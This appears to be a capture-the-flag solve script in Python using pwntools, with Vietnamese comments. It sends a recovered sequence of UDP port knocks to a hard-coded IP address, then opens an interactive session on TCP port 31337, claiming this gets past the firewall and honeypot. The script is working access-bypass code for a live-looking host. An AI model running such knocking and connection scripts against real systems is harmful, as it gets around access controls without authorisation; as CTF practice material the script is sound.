from pwn import *
import time

HOST = '217.26.29.80'

# TỰ ĐIỀN DANH SÁCH PORT BẠN VỪA LẤY ĐƯỢC TỪ TSHARK VÀO ĐÂY (Theo đúng thứ tự)
KNOCK_PORTS = [10000,9997,10006,10003,10007,10002,10003,10009,10003,9991,10007,10002,9990,9995,10003,10006,10007,9993,9998,10009,10004,9992,9993,9991,9999,10008,9994,9990,9990,10008,10003,10002,9995,10001,9998,10007,9992,10009,9993,9991,9996,10009,10001,9997,10000,9994,10004,10000] 

def main():
    context.log_level = 'debug'
    print("[*] Bắt đầu nghi thức gõ cửa bầy Capybara...")
    
    for port in KNOCK_PORTS:
        try:
            # Gửi 1 gói tin UDP để gõ
            r = remote(HOST, port, typ='udp', level='error')
            r.send(b'knock')
            r.close()
            time.sleep(0.1) # Nghỉ một chút để Firewall server kịp ghi nhận
        except Exception:
            pass
            
    print("[+] Gõ cửa xong! Đang luồn qua khe cửa TCP 31337...")
    
    # Kết nối lại vào cửa chính, Honeypot bây giờ chắc chắn đã bị tắt!
    try:
        r = remote(HOST, 31337)
        r.interactive()
    except Exception as e:
        print("[-] Cửa vẫn đóng. Hãy kiểm tra lại xem mảng KNOCK_PORTS đã điền đủ và đúng thứ tự chưa!")

if __name__ == "__main__":
    main()